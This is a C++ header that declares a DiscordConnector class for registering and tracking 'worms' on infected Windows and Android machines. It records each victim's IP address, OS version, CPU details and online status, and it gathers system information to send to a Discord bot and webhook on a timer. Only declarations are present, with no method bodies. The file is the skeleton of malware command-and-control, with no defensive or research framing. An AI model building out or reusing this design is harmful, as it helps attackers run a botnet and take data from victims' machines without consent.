#ifndef DISCORD_CONNECTOR_H
#define DISCORD_CONNECTOR_H

#include <string>
#include <vector>
#include <map>
#include <ctime>

class DiscordConnector {
public:
    struct WormInfo {
        std::string id;
        std::string type; // "windows" or "android"
        std::string status; // "online" or "offline"
        std::string lastSeen;
        std::string ipAddress;
        std::string osVersion;
        std::string cpuInfo;
    };

    DiscordConnector(const std::string& botToken, const std::string& webhookUrl);
    ~DiscordConnector();

    // Worm management
    void registerWorm(const WormInfo& worm);
    void updateWormStatus(const std::string& wormId, const std::string& status);
    void unregisterWorm(const std::string& wormId);

    // Information gathering
    void gatherSystemInfo();
    void sendInformationToBot();
    void updateWebhook();

    // Connection management
    bool connectToBot();
    void disconnectFromBot();
    bool isConnected() const;

    // Configuration
    void setUpdateInterval(int seconds);
    void setWebhookUrl(const std::string& url);

private:
    std::string botToken;
    std::string webhookUrl;
    std::map<std::string, WormInfo> registeredWorms;
    bool connected;
    int updateInterval;
    std::time_t lastUpdate;

    // Internal methods
    std::string generateWormId();
    std::string getCurrentTime();
    std::string getSystemInfo();
    bool sendHttpRequest(const std::string& url, const std::string& data, const std::string& contentType);
    std::string createWebhookPayload();
};

#endif // DISCORD_CONNECTOR_H